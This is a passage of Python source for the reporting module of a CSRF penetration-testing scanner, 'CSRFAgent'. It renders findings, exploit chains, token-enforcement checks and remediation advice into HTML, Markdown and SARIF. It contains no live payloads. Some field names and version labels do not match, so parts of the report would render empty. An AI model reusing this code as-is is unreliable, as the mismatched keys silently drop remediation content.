                "key_findings":       [f.description[:150] for f in confirmed[:5]],
                "business_impact":    self._business_impact(confirmed, correlations),
            },
            "methodology": {
                "phases":         ["Pre-flight", "Discovery", "Baseline",
                                   "Detection", "Verification", "Analysis", "Reporting"],
                "techniques":     list({f.technique for f in findings}),
                "auth_used":      bool(self._cfg.auth_url),
                "dual_role_mode": len(chains) > 0,
                "budget_mode":    cp_summary.get("protection_model", "unknown"),
            },
            "confirmed_findings":  [asdict(f) for f in confirmed],
            "probable_findings":   [asdict(f) for f in probable],
            "exploit_chains":      [c.to_dict() for c in chains if c.exploited],
            "token_enforcement":   [
                {
                    "url":             r.endpoint_url,
                    "token_field":     r.token_field,
                    "token_enforced":  r.token_enforced,
                    "samesite":        r.samesite_enforced,
                    "origin_check":    r.origin_enforced,
                    "evidence":        r.evidence,
                    "recommendations": r.recommendations,
                }
                for r in enforcement
            ],
            "correlations":        correlations,
            "control_plane":       cp_summary,
            "remediation_guide":   self._remediation_guide(confirmed, enforcement),
            "retest_checklist":    self._retest_checklist(confirmed),
        }

        # Write HTML
        out_dir  = self._cfg.output_dir
        os.makedirs(out_dir, exist_ok=True)
        sid      = self._cfg.scan_id
        html_out = os.path.join(out_dir, f"csrf_findings_{sid}.html")
        with open(html_out, "w", encoding="utf-8") as fh:
            fh.write(self._to_html(doc))

        info(f"  Client report (HTML): {html_out}")
        return html_out

    @staticmethod
    def _to_html(doc: Dict) -> str:
        es   = doc.get("executive_summary", {})
        meta = doc.get("scan_metadata", {})
        tp   = doc.get("target_profile", {})
        disc = doc.get("discovery", {})
        summary = doc.get("summary", {})
        
        html_escape = lambda x: html.escape(str(x)) if x is not None else ""

        tmpl = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CSRFAgent v4.0 — Security Assessment Report</title>
    <link href="https://fonts.googleapis.com/css2?family=Outfit:wght@300;400;500;600;700&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
    <style>
        :root {{
            --bg: #09090b;
            --card-bg: rgba(24, 24, 27, 0.7);
            --card-border: rgba(63, 63, 70, 0.4);
            --primary: #8b5cf6;
            --primary-glow: rgba(139, 92, 246, 0.2);
            --text: #f4f4f5;
            --text-muted: #a1a1aa;
            --critical: #ef4444;
            --high: #f97316;
            --medium: #eab308;
            --low: #3b82f6;
            --success: #22c55e;
        }}
        * {{
            box-sizing: border-box;
            margin: 0;
            padding: 0;
        }}
        body {{
            background-color: var(--bg);
            color: var(--text);
            font-family: 'Outfit', sans-serif;
            line-height: 1.6;
            padding: 2rem;
            background-image: radial-gradient(circle at 10% 20%, rgba(139, 92, 246, 0.05) 0%, transparent 40%),
                              radial-gradient(circle at 90% 80%, rgba(59, 130, 246, 0.03) 0%, transparent 45%);
            background-attachment: fixed;
        }}
        .container {{
            max-width: 1400px;
            margin: 0 auto;
        }}
        header {{
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 2rem;
            background: var(--card-bg);
            border: 1px solid var(--card-border);
            border-radius: 16px;
            backdrop-filter: blur(16px);
            margin-bottom: 2rem;
            box-shadow: 0 4px 30px rgba(0, 0, 0, 0.4);
        }}
        .brand {{
            display: flex;
            align-items: center;
            gap: 1rem;
        }}
        .logo-circle {{
            width: 48px;
            height: 48px;
            border-radius: 50%;
            background: linear-gradient(135deg, var(--primary), #3b82f6);
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: 700;
            font-size: 1.5rem;
            box-shadow: 0 0 20px var(--primary-glow);
        }}
        .title-block h1 {{
            font-size: 1.8rem;
            font-weight: 700;
            letter-spacing: -0.5px;
            background: linear-gradient(to right, #fff, var(--text-muted));
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }}
        .title-block p {{
            color: var(--text-muted);
            font-size: 0.9rem;
        }}
        .risk-gauge {{
            display: flex;
            align-items: center;
            gap: 1.5rem;
            background: rgba(0, 0, 0, 0.2);
            padding: 1rem 1.5rem;
            border-radius: 12px;
            border: 1px solid rgba(255, 255, 255, 0.05);
        }}
        .risk-score {{
            font-size: 2.5rem;
            font-weight: 700;
            line-height: 1;
        }}
        .risk-score.critical {{ color: var(--critical); text-shadow: 0 0 15px rgba(239, 68, 68, 0.3); }}
        .risk-score.high {{ color: var(--high); text-shadow: 0 0 15px rgba(249, 115, 22, 0.3); }}
        .risk-score.medium {{ color: var(--medium); text-shadow: 0 0 15px rgba(234, 179, 8, 0.3); }}
        .risk-score.low {{ color: var(--low); text-shadow: 0 0 15px rgba(59, 130, 246, 0.3); }}
        
        .risk-label {{
            display: flex;
            flex-direction: column;
        }}
        .risk-label span {{
            font-size: 0.8rem;
            color: var(--text-muted);
            text-transform: uppercase;
            letter-spacing: 1px;
        }}
        .risk-label strong {{
            font-size: 1.2rem;
            font-weight: 600;
        }}
        
        .metrics-grid {{
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(220px, 1fr));
            gap: 1.5rem;
            margin-bottom: 2rem;
        }}
        .metric-card {{
            background: var(--card-bg);
            border: 1px solid var(--card-border);
            border-radius: 12px;
            padding: 1.5rem;
            text-align: center;
            backdrop-filter: blur(12px);
            transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
        }}
        .metric-card:hover {{
            transform: translateY(-4px);
            border-color: var(--primary);
            box-shadow: 0 10px 20px var(--primary-glow);
        }}
        .metric-value {{
            font-size: 2rem;
            font-weight: 700;
            color: #fff;
            margin-bottom: 0.25rem;
        }}
        .metric-title {{
            font-size: 0.85rem;
            color: var(--text-muted);
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }}

        .dashboard-content {{
            display: grid;
            grid-template-columns: 300px 1fr;
            gap: 2rem;
        }}
        
        .sidebar {{
            background: var(--card-bg);
            border: 1px solid var(--card-border);
            border-radius: 16px;
            padding: 1.5rem;
            height: fit-content;
            backdrop-filter: blur(16px);
        }}
        .sidebar-title {{
            font-size: 0.9rem;
            text-transform: uppercase;
            letter-spacing: 1px;
            color: var(--text-muted);
            margin-bottom: 1rem;
            padding-bottom: 0.5rem;
            border-bottom: 1px solid rgba(255, 255, 255, 0.05);
        }}
        .tab-btn {{
            display: flex;
            align-items: center;
            gap: 1rem;
            width: 100%;
            padding: 1rem;
            border: none;
            background: transparent;
            color: var(--text-muted);
            font-family: inherit;
            font-size: 1rem;
            font-weight: 500;
            text-align: left;
            border-radius: 8px;
            cursor: pointer;
            transition: all 0.2s;
            margin-bottom: 0.5rem;
        }}
        .tab-btn:hover {{
            color: #fff;
            background: rgba(255, 255, 255, 0.03);
        }}
        .tab-btn.active {{
            color: #fff;
            background: var(--primary-glow);
            border: 1px solid var(--primary);
        }}

        .main-panel {{
            display: flex;
            flex-direction: column;
            gap: 2rem;
        }}
        
        .tab-content {{
            display: none;
        }}
        .tab-content.active {{
            display: block;
            animation: fadeIn 0.4s ease-out;
        }}
        
        @keyframes fadeIn {{
            from {{ opacity: 0; transform: translateY(10px); }}
            to {{ opacity: 1; transform: translateY(0); }}
        }}

        .section-card {{
            background: var(--card-bg);
            border: 1px solid var(--card-border);
            border-radius: 16px;
            padding: 2rem;
            backdrop-filter: blur(16px);
            margin-bottom: 2rem;
        }}
        .section-card-title {{
            font-size: 1.4rem;
            font-weight: 600;
            margin-bottom: 1.5rem;
            display: flex;
            justify-content: space-between;
            align-items: center;
            border-bottom: 1px solid rgba(255, 255, 255, 0.05);
            padding-bottom: 0.75rem;
        }}
        
        .vuln-card {{
            background: rgba(0, 0, 0, 0.2);
            border: 1px solid rgba(255, 255, 255, 0.05);
            border-radius: 12px;
            margin-bottom: 1.5rem;
            overflow: hidden;
            transition: all 0.3s;
        }}
        .vuln-card:hover {{
            border-color: rgba(255, 255, 255, 0.15);
        }}
        .vuln-header {{
            padding: 1.25rem;
            display: flex;
            justify-content: space-between;
            align-items: center;
            cursor: pointer;
            background: rgba(255, 255, 255, 0.01);
            user-select: none;
        }}
        .vuln-header:hover {{
            background: rgba(255, 255, 255, 0.03);
        }}
        .vuln-title-group {{
            display: flex;
            align-items: center;
            gap: 1rem;
            flex-grow: 1;
        }}
        .vuln-badge {{
            padding: 0.25rem 0.75rem;
            border-radius: 99px;
            font-size: 0.75rem;
            font-weight: 600;
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }}
        .vuln-badge.critical {{ background: rgba(239, 68, 68, 0.15); color: var(--critical); border: 1px solid var(--critical); }}
        .vuln-badge.high {{ background: rgba(249, 115, 22, 0.15); color: var(--high); border: 1px solid var(--high); }}
        .vuln-badge.medium {{ background: rgba(234, 179, 8, 0.15); color: var(--medium); border: 1px solid var(--medium); }}
        .vuln-badge.low {{ background: rgba(59, 130, 246, 0.15); color: var(--low); border: 1px solid var(--low); }}
        
        .vuln-method {{
            font-family: 'JetBrains Mono', monospace;
            font-weight: 700;
            font-size: 0.85rem;
            padding: 0.2rem 0.5rem;
            border-radius: 4px;
            background: rgba(255, 255, 255, 0.05);
        }}
        .vuln-method.post {{ color: #22c55e; }}
        .vuln-method.get {{ color: #3b82f6; }}
        
        .vuln-path {{
            font-family: 'JetBrains Mono', monospace;
            font-size: 0.95rem;
            color: #fff;
            word-break: break-all;
        }}
        .vuln-chevron {{
            transition: transform 0.2s;
            color: var(--text-muted);
        }}
        .vuln-card.open .vuln-chevron {{
            transform: rotate(90deg);
        }}
        
        .vuln-body {{
            display: none;
            padding: 1.5rem;
            border-top: 1px solid rgba(255, 255, 255, 0.05);
            background: rgba(0, 0, 0, 0.3);
        }}
        .vuln-card.open .vuln-body {{
            display: block;
        }}
        
        .vuln-grid {{
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 1.5rem;
            margin-bottom: 1.5rem;
        }}
        .info-item {{
            margin-bottom: 1rem;
        }}
        .info-label {{
            font-size: 0.8rem;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: var(--text-muted);
            margin-bottom: 0.25rem;
        }}
        .info-value {{
            font-size: 0.95rem;
            color: #fff;
        }}
        .info-value code {{
            font-family: 'JetBrains Mono', monospace;
            background: rgba(255, 255, 255, 0.05);
            padding: 0.1rem 0.3rem;
            border-radius: 4px;
        }}
        
        .code-box {{
            position: relative;
            background: #040405;
            border: 1px solid rgba(255, 255, 255, 0.05);
            border-radius: 8px;
            padding: 1.25rem;
            font-family: 'JetBrains Mono', monospace;
            font-size: 0.85rem;
            color: #e4e4e7;
            overflow-x: auto;
            margin-top: 0.5rem;
        }}
        .copy-btn {{
            position: absolute;
            right: 0.75rem;
            top: 0.75rem;
            background: rgba(255, 255, 255, 0.05);
            border: 1px solid rgba(255, 255, 255, 0.1);
            color: var(--text-muted);
            padding: 0.25rem 0.5rem;
            border-radius: 4px;
            font-family: inherit;
            font-size: 0.75rem;
            cursor: pointer;
            transition: all 0.2s;
        }}
        .copy-btn:hover {{
            background: var(--primary);
            color: #fff;
            border-color: var(--primary);
        }}
        
        .timeline {{
            display: flex;
            flex-direction: column;
            gap: 1rem;
            margin-top: 1rem;
        }}
        .timeline-step {{
            display: flex;
            gap: 1rem;
            align-items: flex-start;
        }}
        .step-num {{
            background: var(--primary-glow);
            border: 1px solid var(--primary);
            width: 24px;
            height: 24px;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 0.8rem;
            font-weight: 600;
            color: #fff;
            flex-shrink: 0;
            margin-top: 0.1rem;
        }}
        .step-text {{
            font-size: 0.9rem;
            color: var(--text-muted);
        }}
        .step-text strong {{
            color: #fff;
        }}

        table {{
            width: 100%;
            border-collapse: collapse;
            margin-top: 1rem;
            font-size: 0.95rem;
        }}
        th, td {{
            padding: 0.75rem 1rem;
            text-align: left;
            border-bottom: 1px solid rgba(255, 255, 255, 0.05);
        }}
        th {{
            color: var(--text-muted);
            font-weight: 500;
            text-transform: uppercase;
            font-size: 0.8rem;
            letter-spacing: 0.5px;
        }}
        tr:hover td {{
            background: rgba(255, 255, 255, 0.01);
        }}
        
        .badge-status {{
            padding: 0.15rem 0.5rem;
            border-radius: 4px;
            font-size: 0.75rem;
            font-weight: 600;
        }}
        .badge-status.success {{ background: rgba(34, 197, 94, 0.15); color: var(--success); border: 1px solid var(--success); }}
        .badge-status.error {{ background: rgba(239, 68, 68, 0.15); color: var(--critical); border: 1px solid var(--critical); }}

        @media (max-width: 1024px) {{
            .dashboard-content {{
                grid-template-columns: 1fr;
            }}
            header {{
                flex-direction: column;
                gap: 1.5rem;
                align-items: flex-start;
            }}
            .risk-gauge {{
                width: 100%;
                justify-content: space-between;
            }}
        }}
    </style>
</head>
<body>
    <div class="container">
        <header>
            <div class="brand">
                <div class="logo-circle">Ω</div>
                <div class="title-block">
                    <h1>CSRFAgent v4.0</h1>
                    <p>Target Security Assessment Report</p>
                </div>
            </div>
            <div class="risk-gauge">
                <div class="risk-score {es.get('risk_level','LOW').lower()}">{es.get('risk_score',0)}</div>
                <div class="risk-label">
                    <span>Risk Level</span>
                    <strong>{es.get('risk_level','LOW')}</strong>
                </div>
            </div>
        </header>

        <div class="metrics-grid">
            <div class="metric-card">
                <div class="metric-value">{summary.get('total_findings',0)}</div>
                <div class="metric-title">Total Findings</div>
            </div>
            <div class="metric-card">
                <div class="metric-value" style="color: var(--critical);">{summary.get('confirmed',0)}</div>
                <div class="metric-title">Confirmed</div>
            </div>
            <div class="metric-card">
                <div class="metric-value" style="color: var(--high);">{summary.get('probable',0)}</div>
                <div class="metric-title">Probable</div>
            </div>
            <div class="metric-card">
                <div class="metric-value">{summary.get('correlations',0)}</div>
                <div class="metric-title">Correlations</div>
            </div>
            <div class="metric-card">
                <div class="metric-value">{summary.get('fp_filtered',0)}</div>
                <div class="metric-title">FP Filtered</div>
            </div>
        </div>

        <div class="dashboard-content">
            <div class="sidebar">
                <div class="sidebar-title">Navigation</div>
                <button class="tab-btn active" onclick="switchTab('vulnerabilities')">
                    <span>🛡️</span> Vulnerabilities
                </button>
                <button class="tab-btn" onclick="switchTab('chains')">
                    <span>⛓️</span> Exploit Chains
                </button>
                <button class="tab-btn" onclick="switchTab('enforcement')">
                    <span>⚙️</span> Token Enforcement
                </button>
                <button class="tab-btn" onclick="switchTab('remediation')">
                    <span>💡</span> Remediation Guide
                </button>
            </div>

            <div class="main-panel">
                <!-- VULNERABILITIES TAB -->
                <div id="vulnerabilities" class="tab-content active">
                    <div class="section-card">
                        <div class="section-card-title">
                            <span>Detected Vulnerabilities</span>
                            <span style="font-size: 0.9rem; color: var(--text-muted);">Click to expand details</span>
                        </div>
                        
                        <div class="vuln-list">
"""

        findings_list = doc.get("confirmed_findings", []) + doc.get("probable_findings", [])
        if not findings_list:
            tmpl += """
                            <div style="text-align: center; padding: 3rem; color: var(--text-muted);">
                                <p style="font-size: 1.2rem; margin-bottom: 0.5rem;">✓ No confirmed CSRF vulnerabilities detected</p>
                                <p style="font-size: 0.9rem;">Target endpoints have successfully validated credentials and cross-origin state changes.</p>
                            </div>
            """
        else:
            for idx, f in enumerate(findings_list):
                sev = f.get("severity", "MEDIUM").upper()
                method = f.get("http_method", "POST").upper()
                c_score = f.get("confidence_score", 0)
                curl_poc = html_escape(f.get("proof_of_concept", ""))
                
                tmpl += f"""
                            <div class="vuln-card" id="vuln-{idx}">
                                <div class="vuln-header" onclick="toggleVuln({idx})">
                                    <div class="vuln-title-group">
                                        <span class="vuln-badge {sev.lower()}">{sev}</span>
                                        <span class="vuln-method {method.lower()}">{method}</span>
                                        <span class="vuln-path">{html_escape(f.get('target_url',''))}</span>
                                    </div>
                                    <div class="vuln-chevron">▶</div>
                                </div>
                                <div class="vuln-body">
                                    <div class="vuln-grid">
                                        <div>
                                            <div class="info-item">
                                                <div class="info-label">Vulnerability Type</div>
                                                <div class="info-value"><strong>{html_escape(f.get('vulnerability_type',''))}</strong></div>
                                            </div>
                                            <div class="info-item">
                                                <div class="info-label">Parameter Affected</div>
                                                <div class="info-value"><code>{html_escape(f.get('parameter','N/A'))}</code></div>
                                            </div>
                                            <div class="info-item">
                                                <div class="info-label">Technique Used</div>
                                                <div class="info-value">{html_escape(f.get('technique',''))}</div>
                                            </div>
                                        </div>
                                        <div>
                                            <div class="info-item">
                                                <div class="info-label">CVSS 3.1 Score</div>
                                                <div class="info-value"><strong>{f.get('cvss_score', 'N/A')}</strong></div>
                                            </div>
                                            <div class="info-item">
                                                <div class="info-label">CVSS Vector</div>
                                                <div class="info-value"><code style="font-size: 0.85rem;">{html_escape(f.get('cvss_vector', 'N/A'))}</code></div>
                                            </div>
                                            <div class="info-item">
                                                <div class="info-label">Reproduction Confidence</div>
                                                <div class="info-value">{c_score}%</div>
                                            </div>
                                        </div>
                                    </div>
                                    
                                    <div class="info-item">
                                        <div class="info-label">Description</div>
                                        <div class="info-value" style="margin-bottom: 1rem; color: #e4e4e7;">{html_escape(f.get('description',''))}</div>
                                    </div>
                                    
                                    <div class="info-item">
                                        <div class="info-label">Business Impact / Scenario</div>
                                        <div class="info-value" style="margin-bottom: 1rem; color: var(--text-muted);">{html_escape(f.get('impact_scenario',''))}</div>
                                    </div>

                                    <div class="info-item">
                                        <div class="info-label">Proof of Concept (cURL)</div>
                                        <div class="code-box">
                                            <button class="copy-btn" onclick="copyToClipboard({idx})">Copy</button>
                                            <pre id="poc-{idx}">{curl_poc}</pre>
                                        </div>
                                    </div>
                                    
                                    <div class="info-item" style="margin-top: 1.5rem;">
                                        <div class="info-label">Verification Steps</div>
                                        <div class="timeline">
"""
                steps = f.get("verification_steps", [])
                for s_idx, step in enumerate(steps, 1):
                    tmpl += f"""
                                            <div class="timeline-step">
                                                <div class="step-num">{s_idx}</div>
                                                <div class="step-text">{html_escape(step)}</div>
                                            </div>
                    """
                tmpl += f"""
                                        </div>
                                    </div>

                                    <div class="info-item" style="margin-top: 1.5rem;">
                                        <div class="info-label">Remediation Recommendation</div>
                                        <div class="info-value" style="color: #a7f3d0; background: rgba(16, 185, 129, 0.05); padding: 1rem; border-radius: 8px; border: 1px solid rgba(16, 185, 129, 0.2);">{html_escape(f.get('remediation',''))}</div>
                                    </div>
                                </div>
                            </div>
                """
        
        tmpl += """
                        </div>
                    </div>
                </div>

                <!-- CHAINS TAB -->
                <div id="chains" class="tab-content">
                    <div class="section-card">
                        <div class="section-card-title">Dual-Role Exploit Chains</div>
"""
        chains = doc.get("exploit_chains", [])
        if not chains:
            tmpl += """
                        <div style="text-align: center; padding: 3rem; color: var(--text-muted);">
                            <p style="font-size: 1.1rem;">No multi-step exploit chains confirmed.</p>
                        </div>
            """
        else:
            for ch in chains:
                tmpl += f"""
                        <div class="vuln-card" style="border-color: var(--primary);">
                            <div class="vuln-header" style="cursor: default;">
                                <div class="vuln-title-group">
                                    <span class="vuln-badge" style="background: var(--primary-glow); color: var(--primary); border: 1px solid var(--primary);">EXPLOITED</span>
                                    <span class="vuln-path">Chain: {html_escape(ch.get('chain_id',''))}</span>
                                </div>
                            </div>
                            <div style="padding: 1.5rem; background: rgba(0,0,0,0.2);">
                                <p style="margin-bottom: 1rem;">{html_escape(ch.get('description',''))}</p>
                                <div class="info-label">Chain Steps</div>
                                <div class="timeline">
"""
                steps = ch.get("steps", [])
                for s_idx, step in enumerate(steps, 1):
                    tmpl += f"""
                                    <div class="timeline-step">
                                        <div class="step-num">{s_idx}</div>
                                        <div class="step-text"><strong>{html_escape(step.get('method',''))} {html_escape(step.get('url',''))}</strong> - {html_escape(step.get('status',''))}</div>
                                    </div>
                    """
                tmpl += """
                                </div>
                            </div>
                        </div>
                """

        tmpl += """
                    </div>
                </div>

                <!-- ENFORCEMENT TAB -->
                <div id="enforcement" class="tab-content">
                    <div class="section-card">
                        <div class="section-card-title">Server-Side Token Enforcement Analysis</div>
                        <p style="color: var(--text-muted); margin-bottom: 1.5rem;">Forensic validation of security controls and HTTP headers per endpoint.</p>
                        <table>
                            <thead>
                                <tr>
                                    <th>Endpoint</th>
                                    <th>Token Status</th>
                                    <th>SameSite Check</th>
                                    <th>Origin Check</th>
                                </tr>
                            </thead>
                            <tbody>
"""
        enfs = doc.get("token_enforcement", [])
        if not enfs:
            tmpl += """
                                <tr>
                                    <td colspan="4" style="text-align: center; color: var(--text-muted); padding: 2rem;">No token enforcement analysis available.</td>
                                </tr>
            """
        else:
            for r in enfs:
                t_badge = '<span class="badge-status success">Enforced</span>' if r.get('token_enforced') else '<span class="badge-status error">Missing</span>'
                ss_badge = '<span class="badge-status success">Lax/Strict</span>' if r.get('samesite') else '<span class="badge-status error">None/Bypass</span>'
                o_badge = '<span class="badge-status success">Validated</span>' if r.get('origin_check') else '<span class="badge-status error">Bypass</span>'
                tmpl += f"""
                                <tr>
                                    <td><code style="font-family: 'JetBrains Mono', monospace; font-size: 0.85rem; color: #fff;">{html_escape(r.get('url',''))}</code></td>
                                    <td>{t_badge}</td>
                                    <td>{ss_badge}</td>
                                    <td>{o_badge}</td>
                                </tr>
                """

        tmpl += """
                            </tbody>
                        </table>
                    </div>
                </div>

                <!-- REMEDIATION TAB -->
                <div id="remediation" class="tab-content">
                    <div class="section-card">
                        <div class="section-card-title">Remediation Guide</div>
                        <div class="info-item">
                            <div class="info-label" style="font-size: 1rem; color: #fff; margin-bottom: 0.5rem;">Detected Framework Profile</div>
                            <div class="info-value" style="margin-bottom: 1.5rem;">Framework: <strong>{html_escape(tp.get('framework','generic').upper())}</strong> | Active Protection: <strong>{html_escape(tp.get('protection_model','unknown').upper())}</strong></div>
                        </div>
                        
                        <div style="display: flex; flex-direction: column; gap: 1.5rem; margin-top: 1rem;">
"""
        guides = doc.get("reremediation_guide", []) or doc.get("remediation_guide", [])
        if not guides:
            tmpl += """
                            <p style="color: var(--text-muted);">No tailored remediation recommendations available for generic profiles.</p>
            """
        else:
            for item in guides:
                tmpl += f"""
                            <div style="background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.05); border-radius: 8px; padding: 1.25rem;">
                                <h3 style="font-size: 1.1rem; font-weight: 600; color: #fff; margin-bottom: 0.5rem;">{html_escape(item.get('title',''))}</h3>
                                <p style="color: var(--text-muted); font-size: 0.95rem; line-height: 1.6;">{html_escape(item.get('description',''))}</p>
                            </div>
                """

        tmpl += """
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script>
        function switchTab(tabId) {
            document.querySelectorAll('.tab-content').forEach(el => el.classList.remove('active'));
            document.querySelectorAll('.tab-btn').forEach(el => el.classList.remove('active'));
            
            document.getElementById(tabId).classList.add('active');
            event.currentTarget.classList.add('active');
        }

        function toggleVuln(idx) {
            const card = document.getElementById('vuln-' + idx);
            card.classList.toggle('open');
        }

        function copyToClipboard(idx) {
            const text = document.getElementById('poc-' + idx).innerText;
            navigator.clipboard.writeText(text).then(() => {
                const btn = document.querySelector('#vuln-' + idx + ' .copy-btn');
                btn.innerText = 'Copied!';
                setTimeout(() => {
                    btn.innerText = 'Copy';
                }, 2000);
            });
        }
    </script>
</body>
</html>
"""
        return tmpl

    @staticmethod
    def _risk_score(confirmed: List, correlations: List, chains: List) -> int:
        score = min(len(confirmed) * 15, 60)
        score += min(len([c for c in correlations if c.get("severity") == "CRITICAL"]) * 10, 20)
        score += min(len([c for c in chains if c.exploited]) * 20, 20)
        return min(score, 100)

    @staticmethod
    def _business_impact(confirmed: List, correlations: List) -> List[str]:
        impacts: List[str] = []
        types = {f.finding_type for f in confirmed}
        if "LOGIN_CSRF" in types:
            impacts.append("Account takeover: attacker can force victim into attacker-controlled account")
        if "MISSING_CSRF_TOKEN" in types or "WEAK_TOKEN_VALIDATION" in types:
            impacts.append("Unauthorised state changes: password/email/profile modification without user consent")
        if "JSON_CSRF_VECTOR" in types:
            impacts.append("API CSRF: JSON endpoints accept forged cross-origin requests")
        if any(c.get("type") == "site_wide_csrf_missing" for c in correlations):
            impacts.append("Site-wide CSRF gap: all state-changing operations are vulnerable")
        if not impacts:
            impacts.append("CSRF vulnerabilities detected — impact depends on application functionality")
        return impacts

    @staticmethod
    def _remediation_guide(confirmed: List, enforcement: List) -> List[Dict]:
        guide: List[Dict] = []
        seen: Set[str] = set()
        for f in confirmed:
            key = f.finding_type
            if key not in seen:
                seen.add(key)
                guide.append({
                    "priority":      "CRITICAL" if f.severity in ("CRITICAL", "HIGH") else "MEDIUM",
                    "finding_type":  f.finding_type,
                    "remediation":   f.remediation,
                    "affects":       [x.endpoint_url for x in confirmed if x.finding_type == key],
                })
        # Add enforcement gaps
        for r in enforcement:
            if not r.token_enforced:
                guide.append({
                    "priority":    "CRITICAL",
                    "finding_type":"TOKEN_NOT_ENFORCED",
                    "remediation": f"Endpoint {r.endpoint_url}: token field present but not validated — "
                                   "add server-side token verification before processing the request.",
                    "affects":     [r.endpoint_url],
                })
        return guide

    @staticmethod
    def _retest_checklist(confirmed: List) -> List[Dict]:
        return [
            {
                "finding_id":   f.finding_id,
                "endpoint":     f.endpoint_url,
                "method":       f.http_method,
                "steps":        f.retest_steps or [
                    f"1. Repeat: {f.curl_poc[:200]}",
                    "2. Confirm server returns HTTP 403 (now correctly rejecting the forged request)",
                    "3. Verify CSRF token is present, unique, and validated server-side",
                ],
            }
            for f in confirmed
        ]

    @staticmethod
    def _to_markdown(doc: Dict) -> str:
        es   = doc["executive_summary"]
        meta = doc["scan_metadata"]
        lines = [
            f"# CSRF Security Assessment Report",
            f"",
            f"**Generated:** {doc['generated_at']}  ",
            f"**Target:** {meta.get('target','')}  ",
            f"**Scan ID:** {meta.get('scan_id','')}  ",
            f"",
            f"---",
            f"",
            f"## Executive Summary",
            f"",
            f"| Metric | Value |",
            f"|--------|-------|",
            f"| Risk Score | **{es['risk_score']}/100 ({es['risk_level']})** |",
            f"| Confirmed Vulnerabilities | {es['confirmed_vulns']} |",
            f"| Probable Vulnerabilities | {es['probable_vulns']} |",
            f"| Confirmed Exploit Chains | {es['exploit_chains']} |",
            f"| Endpoints at Risk | {es['endpoints_at_risk']} |",
            f"",
            f"### Business Impact",
            f"",
        ]
        for impact in es.get("business_impact", []):
            lines.append(f"- {impact}")
        lines += ["", "---", "", "## Confirmed Findings", ""]
        for f in doc.get("confirmed_findings", []):
            lines += [
                f"### {f.get('finding_type','')} — `{f.get('http_method','')} {f.get('endpoint_url','')}`",
                f"",
                f"**Severity:** {f.get('severity','')}  **Confidence:** {f.get('reproduction_confidence',0)}%  ",
                f"",
                f"{f.get('description','')}",
                f"",
                f"**Proof of Concept:**",
                f"```",
                f"{f.get('curl_poc','')}",
                f"```",
                f"",
                f"**Remediation:** {f.get('remediation','')}",
                f"",
            ]
        lines += ["---", "", "## Exploit Chains (Dual-Role Evidence)", ""]
        for ch in doc.get("exploit_chains", []):
            lines += [
                f"### {ch.get('http_method','')} {ch.get('endpoint_url','')}",
                f"",
                f"**Session ID (hashed):** `{ch.get('session_id','')}`  ",
                f"**CSRF Token Present:** {ch.get('csrf_token_present', False)}  ",
                f"**State Change Delta:** {ch.get('state_change_delta', 0):.1%}  ",
                f"**Hash Changed:** {ch.get('hash_changed', False)}  ",
                f"",
                f"#### Timeline",
                f"",
                f"| Time | Role | Action | Status | Detail |",
                f"|------|------|--------|--------|--------|",
            ]
            for ev in ch.get("timeline", []):
                lines.append(
                    f"| {ev.get('ts','')[-8:]} | **{ev.get('role','')}** | "
                    f"{ev.get('action','')} | {ev.get('status','')} | "
                    f"{ev.get('detail','')[:60]} |")
            lines.append("")
        lines += ["---", "", "## Remediation Guide", ""]
        for item in doc.get("remediation_guide", []):
            lines += [
                f"### [{item['priority']}] {item['finding_type']}",
                f"",
                f"{item['remediation']}",
                f"",
                f"**Affects:** {', '.join(item.get('affects', [])[:3])}",
                f"",
            ]
        lines += ["---", "", "*Report generated by CSRFAgent v3.0*", ""]
        return "\n".join(lines)

# ═══════════════════════════════════════════════════════════════════════════════
# §v2-N  EXECUTIVE REPORT GENERATOR (v2.0)
# Full Markdown executive summary + SARIF ruleId mapping
# ═══════════════════════════════════════════════════════════════════════════════

class ExecutiveReportGeneratorV2:
    """
    v2.0 Enhanced report generation.
    Produces:
    1. Full Markdown executive report with business impact + remediation
    2. SARIF 2.1.0 with proper ruleId, precision, and confidence fields
    3. NDJSON audit trail enhancement with phase events
    """

    _CVSS_MAP: Dict[str, str] = {
        "MISSING_CSRF_TOKEN":    "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
        "WEAK_TOKEN_VALIDATION": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:H/A:N",
        "JSON_CSRF_VECTOR":      "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
        "LOGIN_CSRF":            "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N",
        "MULTISTEP_CSRF_GAP":   "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:H/A:N",
        "NULL_ORIGIN_ACCEPTED":  "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:H/A:N",
        "CONTENT_TYPE_BYPASS":   "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
        "WEAK_ORIGIN_CHECK":     "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:M/A:N",
        "GET_CSRF_RISK":         "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:M/A:N",
    }

    _SARIF_RULES: List[Dict] = [
        {"id": "CSRF001", "name": "MissingCSRFToken",
         "shortDescription": {"text": "Missing CSRF token on state-changing endpoint"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "CWE-352"]}},
        {"id": "CSRF002", "name": "WeakTokenValidation",
         "shortDescription": {"text": "CSRF token present but not validated server-side"},
